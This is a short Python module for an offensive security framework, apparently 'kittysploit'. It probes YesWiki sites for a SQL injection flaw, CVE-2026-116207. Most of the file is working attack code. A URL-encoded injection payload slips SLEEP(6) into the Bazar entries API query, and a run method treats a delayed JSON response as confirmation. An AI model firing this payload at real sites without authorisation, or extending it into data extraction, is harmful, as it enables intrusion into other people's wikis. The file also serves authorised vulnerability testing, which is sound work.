#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116207 — YesWiki Bazar SQL injection time probe."""

from __future__ import annotations

import time

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_QUERY = (
    "/?api/forms/2/entries&query="
    "bf_latitude.%22x%60%2CSLEEP%286%29%20AS%20injected_delay%2Ctag%20AS%20%60y%22%3D%3Dignored"
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "YesWiki CVE-2026-116207 SQL injection probe",
        "description": "Runs SLEEP(6) in searchfields/query and measures response delay.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-116207"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-116207"],
        "tags": ["yeswiki", "sqli", "cve-2026-116207", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": ["scanner/http/yeswiki_cve_2026_116207_detect"],
            },
        },
    }

    def run(self):
        start = time.monotonic()
        r = self.http_request("GET", _QUERY, allow_redirects=False, timeout=55)
        elapsed = time.monotonic() - start
        if not r or int(r.status_code or 0) != 200:
            print_error("API did not return 200")
            return False
        body = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "json" not in ct:
            print_error("Not JSON")
            return False
        if elapsed < 6:
            print_error(f"Delay {elapsed:.1f}s below threshold")
            return False
        if not any(m in body for m in ("id_fiche", '"bf_', "html_output")):
            print_error("Unexpected body")
            return False
        print_success(f"YesWiki SQLi time oracle ({elapsed:.1f}s)")
        self.set_info(severity="high", cve="CVE-2026-116207", delay_s=round(elapsed, 2))
        return True